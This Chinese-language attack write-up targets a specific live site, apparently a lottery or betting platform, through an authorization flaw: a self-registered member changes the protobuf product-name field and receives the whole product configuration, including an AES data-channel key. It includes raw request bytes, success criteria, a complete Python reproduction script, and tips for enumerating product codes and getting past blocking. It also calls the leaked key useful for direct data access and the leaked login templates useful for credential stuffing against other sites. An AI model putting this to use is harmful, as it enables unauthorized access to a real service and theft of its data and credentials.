# s123321.com /c/l：f7 产品名越权 → 整份代理端产品配置

## 0. 结论（一句话）

`POST /c/l` 的请求体 **f7 产品名**就是权限边界：任意零凭据自助注册的普通会员账号（memberType=3），
把 f7 从默认 `bmw080923` 换成产品族名 `VenusExpress`，服务端即返回
**HTTP 200 / 594,938 字节 / f1=20000** 的整份产品运行配置，包含：

- **f17** `DataServerResponseModel`：WebApi 数据服务地址 + **32 字节 AES 数据通道密钥**
- **f12**：**156 条**投注插件完整定义（每条形如 `{名称: "...", PluginSetting: "{...}"}`，合计 481,934B）
- **f13**：**15 条**下游系统接入清单，含服务端下发的真实域名；部分条目自带网站自动化登录页 **DoLogin** JS 模板
- **f16** 运营公告 14,759B、**f21** 47 条彩种记录、**f36** 27 个彩种代码、**f44** 品牌域名等

对照实验证明这不是「账号有特权」，而是「产品名决定下发哪一段」：
`f7=venuspro` 与基线逐字段同形（无任何配置段）；`f7=VenusAdmin` / `f7=venus` 只下发 f34 更新包 URL。
**VenusExpress 是唯一命中的产品码**，而它是客户端字符串池里的产品族名，不是密码。

同族协议/信封细节见 KB 622（`/c/*` 双信封）；建号见 KB 666；本协议登录会话见 KB 667。本条只讲**产品名越权配置下发**。

---

## 1. 前置条件

1. **一个普通会员账号**：按 KB 666 用 `POST /c/u` 零凭据自助注册即可（无需短信/邮箱/管理凭据）。
   - 本条验证使用的是一枚自助注册的普通会员号（账号/口令已脱敏，不复用）。
   - `memberType=3`（普通会员）就够，**不需要任何后台或代理身份**。
2. **产品名**：`VenusExpress` —— 来自客户端 `166.exe` / Venus 族（VenusAdmin、VenusPlan、VenusExpress、
   VenusBotWX、VenusBotQQ、VenusGWIN …）的字符串池 / 产品族名。逆向可得，不是凭据。
3. **直连目标 443**：Cloudflare 前置，明文 protobuf 信封即可通过。
   - `requests`：`trust_env=False`、`verify=False`
   - `curl`：`--noproxy '*'`；本机 DNS 被 TUN 劫持成 198.18.x 时用 `--resolve <host>:443:<真实A>`
4. **信封**：`Content-Type: application/x-protobuf+plain` 与 `Accept: application/x-protobuf+plain`
   （必须一致，否则会被当 JSON/其他格式处理）。plain 信封**不需要**协议密钥；`+ab` 才需要（KB 622）。
5. 发包间隔 ≥3s、并发 1；响应先落盘再离线解析，避免重复打目标。

---

## 2. 请求真值

### 2.1 信封

```
POST /c/l HTTP/1.1
Host: s123321.com
Content-Type: application/x-protobuf+plain
Accept: application/x-protobuf+plain
Content-Length: <n>

<裸 protobuf>
```

### 2.2 body 字段（顺序无关）

| field | wire | 实测值 / 含义 |
|---|---|---|
| 1 | 2 (string) | 会员账号（必填） |
| 2 | 2 (string) | 登录口令（必填） |
| 6 | 0 (varint) | `5` —— 客户端类型/渠道（照抄） |
| **7** | 2 (string) | **产品名 —— 权限边界。默认 `bmw080923`；命中值 `VenusExpress`** |
| 8 | 2 (string) | `2.18.0` —— 客户端版本（照抄） |
| 9 | 0 (varint) | `1`（照抄） |

命中请求的明文 protobuf 形态（以 16 字节账号、17 字节口令、12 字节产品名为例）：

```
0a10 <account 16B>          # f1
1211 <password 17B>         # f2
3005                        # f6 = 5
3a0c 56656e757345787072657373   # f7 = "VenusExpress"  (12B)
4206 322e31382e30           # f8 = "2.18.0"         (6B)
4801                        # f9 = 1
```

> 长度前缀必须与真实字符串长度一致（例如 `VenusExpress` = 12 → `0x0c`）。
> 手工改包最容易在这里出错；用下方 `f_str()` 生成。

### 2.3 命中响应（594,938B / f1=20000）

顶层 1384 个字段，关键字段：

| field | 内容 |
|---|---|
| 1 | varint `20000`（成功码；**不要单独用它当判据**） |
| 12 | 156 条插件定义，合计 481,934B |
| 13 | 15 条下游系统接入清单（含真实域名，部分带 DoLogin 模板） |
| 16 | 运营公告 14,759B |
| 17 | `DataServerResponseModel`：`{"1":"webapi","2":"线路1","3":"https://<HOST>/","4":"WebApi","5":"<32B AES KEY>"}` |
| 18 | `"VIP3"` |
| 21 | 47 条彩种记录 |
| 36 | 27 个彩种代码 |
| 37 / 38 | `1000000` / `20`（额度/比例类整数） |
| 44 | 品牌域名（形如 `<brand>.com`，已脱敏） |

`f17` 的结构是明确的键值模型（1=名称、2=线路名、3=WebApi 基址、4=类型、5=AES 密钥）。
拿到 `3` + `5` 后即可按同一套数据通道协议向 WebApi 发加密请求（信封与密钥用法参考 KB 622）。

### 2.4 阴性 / 边界对照（必做，否则无法断言越权）

| f7 取值 | 响应 | 是否含 f12/f13/f17 |
|---|---|---|
| `bmw080923`（默认基线） | 200 / ≈2,817B / f1=40000 / f2「没有可用的彩种」 | 否 |
| `venuspro` | 200 / ≈2,817B，与基线逐字段同形 | 否 |
| `VenusAdmin` | 200 / ≈2,922B，仅 f34（AppVersionLatest 更新包 URL） | 否 |
| `venus` | 200 / ≈2,909B，仅 f34 | 否 |
| **`VenusExpress`** | **200 / 594,938B / f1=20000** | **是** |

⇒ 同一账号、同一口令、同一时刻，仅 f7 一个字段不同 → 下发内容差两个数量级。
权限判断没有落在账号上，而是落在请求体里的产品名上。

---

## 3. 判据（三条全中才算成立）

1. `POST /c/la` 空体 → 200 / 4B `08a09c01`（f1=20000，通道可用）。
2. `POST /c/l` f7=默认值 → 200 / ≈2.8KB，f1=40000、f2「没有可用的彩种」、无 f12/f13/f17（基线正常）。
3. 同账号同口令、仅 f7 改成 `VenusExpress` → 200 / **≥数百 KB**，f1=20000，且
   **f17 有 5 个键值、f12 计数 156、f13 计数 15**。

只看 f1 或只看 HTTP 状态码都会误判；用「报文长度 + f12/f13/f17 同时出现」三件套判定。

---

## 4. 复现脚本（gate → 基线 → 命中 → 追加对照，共 4 发）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""s123321.com /c/l f7 产品名越权配置拉取
用法: python s123321_c_l_product_f7.py <HOST> <ACCOUNT> <PASSWORD> [PRODUCT]
默认 PRODUCT=VenusExpress。脚本顺序: /c/la 闸门 -> f7 基线 -> f7 命中 -> f7=venuspro 对照。
每发之间 sleep 3s，并发 1。响应落盘 resp_*.bin，便于离线复算。
"""
import sys, ssl, time, json, http.client

def varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        out += bytes([b | 0x80]) if n else bytes([b])
        if not n:
            return out

def f_str(field, s):
    b = s.encode() if isinstance(s, str) else s
    return varint(field << 3 | 2) + varint(len(b)) + b

def f_varint(field, n):
    return varint(field << 3 | 0) + varint(n)

def login_body(account, password, product, version="2.18.0"):
    return (f_str(1, account) + f_str(2, password) + f_varint(6, 5) +
            f_str(7, product) + f_str(8, version) + f_varint(9, 1))

def post(host, path, body):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    # host 可传真实 A，但要保留 Host/SNI 为域名时用自定义连接/或 --resolve
    conn = http.client.HTTPSConnection(host, 443, timeout=40, context=ctx)
    conn.request("POST", path, body=body, headers={
        "Content-Type": "application/x-protobuf+plain",
        "Accept": "application/x-protobuf+plain",
        "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/62.0.3202.9 Safari/537.36"),
    })
    r = conn.getresponse()
    data = r.read()
    conn.close()
    return r.status, data

def rd_varint(buf, i):
    n = s = 0
    while True:
        b = buf[i]; i += 1
        n |= (b & 0x7F) << s
        s += 7
        if not b & 0x80:
            return n, i

def parse_fields(buf):
    """返回 [(field_no, wire_type, value)]，value 对 wt=2 是 bytes，对 wt=0 是 int。"""
    i, out = 0, []
    while i < len(buf):
        tag, i = rd_varint(buf, i)
        f, wt = tag >> 3, tag & 7
        if wt == 0:
            v, i = rd_varint(buf, i)
        elif wt == 2:
            ln, i = rd_varint(buf, i)
            v = buf[i:i + ln]; i += ln
        elif wt == 5:
            v = buf[i:i + 4]; i += 4
        elif wt == 1:
            v = buf[i:i + 8]; i += 8
        else:
            raise ValueError("bad wire type %d at %d" % (wt, i))
        out.append((f, wt, v))
    return out

def summarize(tag, st, data):
    print("%s HTTP=%s len=%d" % (tag, st, len(data)))
    if not data:
        return
    try:
        fields = parse_fields(data)
    except Exception as e:
        print("   parse error: %r; head=%s" % (e, data[:64].hex()))
        return
    counts = {}
    for f, wt, v in fields:
        counts[f] = counts.get(f, 0) + 1
        if f in (1, 2, 4, 8, 44):
            show = v if wt == 0 else (v[:120].decode("utf-8", "replace"))
            print("   f%d=%r" % (f, show))
        elif f in (12, 13, 15, 16, 17):
            print("   f%d -> %s" % (f, ("%dB" % len(v)) if wt == 2 else v))
    for k in (12, 13, 17):
        print("   count[f%d]=%d" % (k, counts.get(k, 0)))
    # f17 子结构：只报键和密钥长度，不打印密钥值
    for f, wt, v in fields:
        if f == 17 and wt == 2:
            try:
                sub = {sf: (sv if swt == 0 else sv.decode("utf-8", "replace"))
                       for sf, swt, sv in parse_fields(v)}
                key = str(sub.get(5, ""))
                sub[5] = "<%dB key REDACTED>" % len(key.encode())
                print("   f17=%s" % json.dumps(sub, ensure_ascii=False))
            except Exception as e:
                print("   f17 parse error: %r" % e)

def main():
    host = sys.argv[1]; acct = sys.argv[2]; pw = sys.argv[3]
    product = sys.argv[4] if len(sys.argv) > 4 else "VenusExpress"

    st, d = post(host, "/c/la", b"");          summarize("[1] /c/la gate   ", st, d)
    open("resp_la.bin", "wb").write(d); time.sleep(3)

    st, d = post(host, "/c/l", login_body(acct, pw, "bmw080923"))
    summarize("[2] baseline f7  ", st, d)
    open("resp_baseline.bin", "wb").write(d); time.sleep(3)

    st, d = post(host, "/c/l", login_body(acct, pw, product))
    summarize("[3] hit f7=%s" % product, st, d)
    open("resp_hit.bin", "wb").write(d); time.sleep(3)

    st, d = post(host, "/c/l", login_body(acct, pw, "venuspro"))
    summarize("[4] control venuspro", st, d)
    open("resp_control.bin", "wb").write(d)

if __name__ == "__main__":
    main()
```

要点：

- 三发/四发之间 `sleep 3`，并发 1；响应全部落盘。
- `f17` 的子结构用同一套 varint/length-delimited 解析即可；脚本只打印密钥**长度**，不打印值。
- 若命中响应很大，先看 `count[f12]`、`count[f13]`、`count[f17]` 三个计数，再逐个展开。

---

## 5. 响应里值得继续用的部分

| 字段 | 价值 |
|---|---|
| f17[3] + f17[5] | WebApi 基址 + 32B AES 数据通道密钥 → 按同族协议直连数据面（KB 622 的信封） |
| f12（156 条） | 投注/计划类插件名 + `PluginSetting` JSON：暴露业务参数、彩种、结算规则与后端接口名 |
| f13（15 条） | 下游系统名 + 真实域名（服务端下发，不在前端源码里）；部分条目 `f9` 为 DoLogin 模板，含 `account`/`password`/`code` 三个占位符 → 可作横向站点自动化登录/撞库的现成骨架 |
| f44 / f18 / f16 / f21 / f36 | 品牌域名、等级、公告、彩种表 → 用于确认同一套产品族的其它部署 |

注意：f13 里的域名属于下游/关联资产，**入库与汇报时只保留结构，不逐条搬真实域名**；复现时从响应里现取。

---

## 6. 失败原因对照

| 现象 | 根因 / 处理 |
|---|---|
| 200 / ≈2.8KB，f1=40000、"没有可用的彩种" | 正常基线。说明 f7 还是默认值或产品名未被该部署接受 —— 检查 f7 长度前缀与取值 |
| 200 / ≈2.9KB，只有 f34 | f7 是管理端/其它产品族名（VenusAdmin、venus 等），该产品码只下发更新包 URL，不含运营配置 |
| 200 但报文几百 B / 解析失败 | 信封不对（Content-Type/Accept 必须同为 `application/x-protobuf+plain`），或 body 长度前缀写错 |
| 403，43B JSON，而 `GET /` 返回 200 | 路径级/地区策略，**不是频控**（KB 665 已证否「4 发/10 分钟/IP」说法）。换全新出口单发 `/c/la` 定性 |
| 200 返回 HTML / 拦截页 | 走了本机代理 / TUN / CDN 拦截页。`--noproxy '*'`、`trust_env=False`、必要时 `--resolve` |
| 返回 41B / f2「账号不存在或者密码错误」 | 账号没建成或口令错，先按 KB 666 建号并复核 |
| 账号能登录但 f7 命中仍无配置 | 产品族名不对：从客户端字符串池枚举产品码（Venus* 族），逐个单发试，别并发猛刷 |
| TLS/SNI 错 | 用真实域名做 Host/SNI，不要裸 IP |

---

## 7. 边界与诚实结论

- **已证**：普通会员账号 + 正确 f7 = 服务端主动下发整份产品运行配置（含 AES 数据通道密钥）；
  同一账号仅改 f7 即在天差地别的报文之间切换，且 venuspro/venus/VenusAdmin 三种取值都是阴性 —— 权限边界确实在 f7。
- **已证**：泄露内容由服务端生成（WebApi 基址是 `https://<HOST>/`，插件 156 条与 15 条下游清单都是服务端下发的），
  不是客户端本地拼装或缓存。
- **未证**：用 f17 的 AES 密钥实际打开数据面（本次只验证到配置下发）；
  下游系统域名是否仍存活、DoLogin 模板能否直接用于某站点、是否可据此拿到后台/服务器权限，均需逐个单独验证，不要外推。
- 测试账号会在目标侧长期存在；验证后按需记录/清理。